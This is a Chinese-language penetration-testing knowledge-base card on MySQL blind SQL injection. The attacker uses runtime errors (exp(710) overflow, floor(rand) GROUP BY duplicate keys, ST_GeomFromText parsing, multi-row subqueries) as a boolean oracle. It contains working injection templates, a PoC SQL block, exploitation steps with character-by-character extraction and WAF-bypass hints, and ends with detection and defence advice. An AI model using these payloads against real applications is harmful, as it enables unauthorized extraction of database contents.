---
id: web-generic-sqli-runtime-error-blind-oracle-exp-spatial-floor-subquery
title: 基于运行时错误的 SQL 盲注：exp/cot/pow 溢出、floor(rand) GROUP BY、ST_GeomFromText 动态解析与子查询多行报错 作为条件化布尔 oracle
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-runtime-error-conditional-blind-oracle
tags:
- sqli
- mysql
- blind
- runtime-error
- error-oracle
- exp
- floor-rand
- spatial-functions
- st-geomfromtext
- subquery-error
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1329
  verified_at: '2026-12-16T18:40:02+08:00'
  notes: 已对照原文全文核对（无图片）：exp(709+c-ascii('a')) 递减法、pow(2,1024)/cot(0)/exp(710) ERROR 1690、1/0 仅 warning 与 log(-1) 不报错、floor(rand(0)*2)x group by if(1,x,0) ERROR 1062 与 if(0,x,0) 正常、ST_X(LINESTRING(mads)) 解析期 ERROR 1367 无法条件化、IF(1,ST_X(ST_GeomFromText('POINT(mads)')),0) ERROR 3037 与 IF(0,...) 正常、ST_MPointFromText('MULTIPOINT (mads)')、动态解析变体 ST_X(MADS)/ST_MPointFromText('MADS')/ST_GeomFromText('MADS')、select if(1,(select user from user),0) ERROR 1242 均与原文一致；标题/别名/正文无赛事名与 CTF 名称；无 sources/URL/作者/文章ID；原文未标注 MySQL 版本区间（仅引用 5.7 文档与本地测试），未设 affected_versions；dedup top 为自身，其余为不同链。
url: /docs/web/generic/sqli/web-generic-sqli-runtime-error-blind-oracle-exp-spatial-floor-subquery/
draft: false
kb_aliases:
- 基于运行时错误的盲注
- 运行时错误盲注
- runtime error blind sqli
- 报错成败盲注
- exp 递减盲注
- ST_GeomFromText 报错盲注
- ST_MPointFromText 盲注
- floor rand 条件盲注
- 子查询返回多行盲注
- 无错误回显盲注
---

## 一句话结论

当注入点所在页面对「SQL 正常执行」与「SQL 执行期报错」只返回两种可区分的响应（如“登录失败”与“数据库操作失败”、200 与 500），既无错误内容回显也无时间函数可用时，可把待测条件包进 `IF()`/`CASE`/`GROUP BY`，让一个分支触发**运行时（执行期）**错误（`exp`/`pow`/`cot` 数值溢出、`floor(rand)` 配合 `GROUP BY` 的重复键错误、`ST_GeomFromText`/`ST_MPointFromText` 动态解析非法 GIS 数据、子查询返回多行 ERROR 1242），另一分支返回正常值，从而以“执行失败/成功”为布尔 oracle 逐字符盲注数据；关键是要用执行期才报错、能被条件控制是否执行的载体，解析期预检就报错的写法（如 `ST_X(LINESTRING(mads))`）不能用。

## 原理

- **两种响应的 oracle 本质**：应用只需能区分「SQL 语句执行失败（数据库错误分支）」和「SQL 执行成功但业务结果为空/失败」两种页面或状态码，错误内容是否回显无关紧要。把 SQL 条件的真假映射为「语句执行期是否报错」，就得到 1 bit 的布尔 oracle；相比时间盲注不需要 `sleep`/`benchmark`，相比普通内容布尔盲注在“查询无结果”与“查询出错”不可分时仍可用。
- **为何强调“运行时”错误**：MySQL 解释器在解析/预检查阶段就会检查某些函数的参数合法性，这类错误在 `IF()` 选分支之前就发生——例如 `SELECT IF(1, ST_X(LINESTRING(mads)), 0)` 和 `IF(0, ST_X(LINESTRING(mads)), 0)` 都会报 `ERROR 1367 Illegal non geometric ... value found during parsing`，条件无法影响报错与否。只有执行期按分支求值才报错的载体（`exp(710)`、`floor(rand)` 分组、`ST_GeomFromText('POINT(mads)')`、多行子查询等）才能做条件 oracle。
- **数值函数溢出（`exp`/`pow`/`cot`）**：`exp(709)` 约 8.2e307 在 DOUBLE 范围内合法，`exp(710)` 超出 DOUBLE 上限抛 `ERROR 1690 (22003): DOUBLE value is out of range`，执行失败；`pow(2,1024)`、`cot(0)` 等价报 1690。`IF(cond, 1, exp(710))` 或 `CASE WHEN cond THEN 1 ELSE exp(710) END` 中条件真返回 1 正常、条件假执行 `exp(710)` 失败。也可用递减法：`exp(709 + c - ascii('a'))`，`c` 从最大可见字符 126 开始必溢出失败，逐次 `c--` 直到 `c == ascii('a')=97` 时变成 `exp(709)` 成功，从而求出字符码。反例：`SELECT 1/0` 在 MySQL 只产生 warning 返回 NULL、`log(-1)` 也不报错，均不能作 oracle。
- **`floor(rand)` 配合 `GROUP BY` 条件化**：`SELECT count(*), floor(rand(0)*2) x FROM mysql.user GROUP BY if(cond, x, 0)`。`floor(rand(0)*2)` 的 0,1,1… 序列在 GROUP BY 建立唯一键虚表时被多次求值，条件为真时分组键涉及 `x` 会触发 `ERROR 1062 Duplicate entry '1' for key '<group_key>'`（执行失败）；`if(0, x, 0)` 时分组键恒为 0 不报错。`floor(rand)` 的报错依赖 rand 的多次求值与足够行数的表（分组源表行数过少可能不触发）。
- **空间函数动态解析**：`ST_GeomFromText`、`ST_MPointFromText` 在**执行期**从文本解析几何对象，参数非法时抛 `ERROR 3037 (22023): Invalid GIS data provided to function st_geometryfromtext`。因此 `IF(cond, ST_X(ST_GeomFromText('POINT(mads)')), 0)`：条件真时执行非法解析并报错，条件假时不求值、正常返回 0。对应 `MULTIPOINT` 用 `ST_MPointFromText('MULTIPOINT (mads)')`；同样的动态解析变体还有 `IF({cond}, ST_X(MADS), 0)`、`IF({cond}, ST_MPointFromText('MADS'), 0)`、`IF({cond}, ST_GeomFromText('MADS'), 0)`。要点是选「运行期解析变量」的函数来绕过解释器预检查。
- **子查询返回多行**：`SELECT IF(1, (SELECT user FROM user), 0)` 在条件真时执行子查询，返回多行触发 `ERROR 1242 (21000): Subquery returns more than 1 row`；`IF(0, ...)` 不执行子查询，返回 0 正常。`CASE WHEN cond THEN (select 1 union select 2) ELSE 1 END` 是等价写法。
- **为什么能提取数据**：oracle 成立后，把待测条件写成 `ascii(substr((子查询), pos, 1)) = N` 或 `> N` 的布尔表达式，结合二分即可逐位确定字符；所有条件都在数据库执行期由 IF/CASE/IF() 决定是否触发报错，应用只暴露“成功/失败”二元信号即可完成盲注。

## 触发条件

- 存在 SQL 注入点，且可构造条件表达式进入 SQL（可闭合引号或数字型上下文）。
- 服务端对「SQL 执行失败」与「SQL 执行成功但无结果/业务失败」给出可区分的两种响应（页面文案、状态码、跳转等）；不需要回显具体错误信息。
- 后端为 MySQL（原文测试环境行为：`exp(710)`/`pow(2,1024)`/`cot(0)` 报 1690、`floor(rand)` + `GROUP BY` 报 1062、`ST_GeomFromText` 报 3037、多行子查询报 1242；`1/0` 仅 warning 无效）。
- 相关函数（`exp`/`pow`/`cot`、`floor`/`rand`、`ST_*`、子查询、`if`/`case`）未被 WAF 拦截或无参数化防护；使用 `floor(rand)` 时表行数足够触发重复键。

## 利用步骤

1. **确认双响应**：向注入点提交必然出错的 SQL（如 `exp(710)`）与正常值，观察页面是否出现两种不同响应（例如“数据库操作失败” vs “登录失败”、500 vs 200），确认“执行失败/成功”可区分。
2. **验证最简 oracle**：`IF(1, 1, exp(710))` 应答正常、`IF(0, 1, exp(710))` 应答失败；或测试 `CASE WHEN (1=1) THEN 1 ELSE exp(710) END`。
3. **按过滤情况选运行时错误载体**：
   - 数值溢出：`IF(cond, 1, exp(710))`、`IF(cond, 1, pow(2,1024))`、`IF(cond, 1, cot(0))`，或用递减法 `exp(709 + c - ascii(substr(...)))` 从 `c=126` 递减到首次成功；
   - 分组报错：`SELECT count(*), floor(rand(0)*2) x FROM <多行表> GROUP BY if(cond, x, 0)`；
   - 空间函数：`IF(cond, ST_X(ST_GeomFromText('POINT(mads)')), 0)` 或 `IF(cond, ST_MPointFromText('MULTIPOINT (mads)'), 0)`；
   - 多行子查询：`IF(cond, (SELECT user FROM user), 0)`。
4. **排除无效载体**：不要用 `ST_X(LINESTRING(mads))` 这类在解析期就报错的写法（`IF(0, ...)` 仍报 1367），也不要用只产生 warning 的 `1/0` 或 `log(-1)`。
5. **逐字符提取**：将 cond 设为 `ascii(substr((SELECT database()),pos,1)) > mid` 或 `= guess` 做二分/递减；每次以响应是否进入“数据库错误”分支判断条件真假，拼出库名、表名与数据。
6. **组合约束处理**：若 `if`/`case` 被拦可换等价布尔表达式或 `CASE`；若空格/引号被过滤，用注释/十六进制等变形（属其它通用绕过，不改变“运行时错误 oracle”原理）。

## PoC

```sql
-- 1) 运行时数值溢出：ERROR 1690 (22003): DOUBLE value is out of range
SELECT exp(710);
SELECT pow(2,1024);
SELECT cot(0);

-- 反例：不报错/仅 warning，不能做 oracle
SELECT 1/0;     -- 返回 NULL + 1 warning
SELECT log(-1);

-- 2) 递减法求 ascii('a')：c 从 126 递减，参数 = 709 + c - ascii('a')
SELECT exp(709 + 126 - ascii('a'));   -- 参数 > 709，执行失败
SELECT exp(709 + 97  - ascii('a'));   -- 参数 = 709，= exp(709)，执行成功
-- 注入形态：IF(cond, 1, exp(710)) / CASE WHEN cond THEN 1 ELSE exp(710) END

-- 3) floor(rand) 条件化：条件为真时 ERROR 1062 Duplicate entry
SELECT count(*), floor(rand(0)*2) x FROM mysql.user GROUP BY if(1, x, 0);   -- 报错
SELECT count(*), floor(rand(0)*2) x FROM mysql.user GROUP BY if(0, x, 0);   -- 正常

-- 4) 空间函数动态解析：条件为真时 ERROR 3037 Invalid GIS data
SELECT IF(1, ST_X(ST_GeomFromText('POINT(mads)')), 0);    -- 报错
SELECT IF(0, ST_X(ST_GeomFromText('POINT(mads)')), 0);    -- 正常返回 0
SELECT IF({cond}, ST_MPointFromText('MULTIPOINT (mads)'), 0);
-- 动态解析变体
SELECT IF({cond}, ST_X(MADS), 0);
SELECT IF({cond}, ST_MPointFromText('MADS'), 0);
SELECT IF({cond}, ST_GeomFromText('MADS'), 0);
-- 解析期预检反例：无论条件真假都 ERROR 1367
SELECT IF(1, ST_X(LINESTRING(mads)), 0);
SELECT IF(0, ST_X(LINESTRING(mads)), 0);

-- 5) 子查询返回多行：条件为真时 ERROR 1242 (21000)
SELECT if(1, (SELECT user FROM user), 0);   -- 报错 Subquery returns more than 1 row
SELECT if(0, (SELECT user FROM user), 0);   -- 正常返回 0
```

```text
通用 oracle 模板（{cond} 为待测布尔条件，{cond} 为真 → 执行报错；也可对调分支使真 → 正常）
IF({cond}, 1, exp(710))
CASE WHEN ({cond}) THEN 1 ELSE exp(710) END
SELECT count(*), floor(rand(0)*2) x FROM <多行表> GROUP BY if({cond}, x, 0)
IF({cond}, ST_X(ST_GeomFromText('POINT(mads)')), 0)
IF({cond}, (SELECT <多列/多行子查询>), 0)
```

## 变体与关联

- **exp(710) oracle 的具体题型**：登录页 error/fail 差分 + 反斜杠闭合 + rlike hex 滚动爆破见 [[web-generic-sqli-mysql-exp-710-boolean-oracle]]；MySQL 8.0 `TABLE` 替代 select 配合 `if(cond, exp(710), 1)` 见 [[web-generic-sqli-mysql8-table-keyword-exp-error-bypass]]；数字型 IN() 上下文 + FROM/FOR + ascii 免引号见 [[web-generic-sqli-in-numeric-exp710-from-for-ascii-bypass]]。本卡是「运行时错误盲注」总法，覆盖 exp 递减/IF 形式、floor(rand) 条件化、空间函数动态解析与多行子查询等载体。
- **floor(rand) 的触发边界**：种子序列、二次求值与表行数对是否报错的影响见 [[web-generic-sqli-mysql-floor-rand-groupby-trigger-mechanics]]。
- **报错回显（错误信息带数据）与替代函数矩阵**：见 [[web-generic-sqli-error-based-extraction]]、[[web-generic-sqli-mysql-alternative-error-functions-version-matrix]]。
- **子查询多行作为盲注 oracle 的另一写法**：`CASE WHEN (cond) THEN 1 ELSE (select 1 union select 2) END` 见 [[web-generic-sqli-blind-ascii-case-restore-login]]。
- **其它数据库的同类错误 oracle**：Oracle 除零/错误差分见 [[web-generic-sqli-oracle-login-error-diff-divzero-ascii-blind]]，达梦 `exp(710)`/`1/0` 见 [[web-generic-sqli-dameng-dmsql-error-boolean-oob-systables]]，MSSQL 除零表达见 [[web-generic-sqli-mssql-login-str-divzero-expression-waf-bypass]]。
- **边界**：解析期预检报错的函数不能条件化；`1/0` 等只告警不失败；若应用不区分 DB 错误与业务失败（统一提示/统一跳转），该 oracle 不成立，需改用内容布尔/时间盲注或带外。

## 检测与防御

- **检测**：请求参数出现 `exp(71`、`exp(709`、`pow(2,1024)`、`cot(0)`、`floor(rand(` 与 `group by` 组合、`ST_GeomFromText`/`ST_MPointFromText`、`IF(` 内嵌子查询等特征；同一参数短时间内响应在“数据库错误”与“正常业务失败”间规律交替；数据库日志出现 1690/1062/3037/1242 等错误码反复出现。
- **防御**：参数化查询/预编译，禁止拼接；生产环境统一错误处理，不向用户区分数据库错误与业务失败（降低 oracle 可分辨性），同时关闭详细报错回显；数据库账号最小权限；WAF 覆盖上述函数/表达式组合；登录等敏感接口加失败次数限制、验证码与延迟。
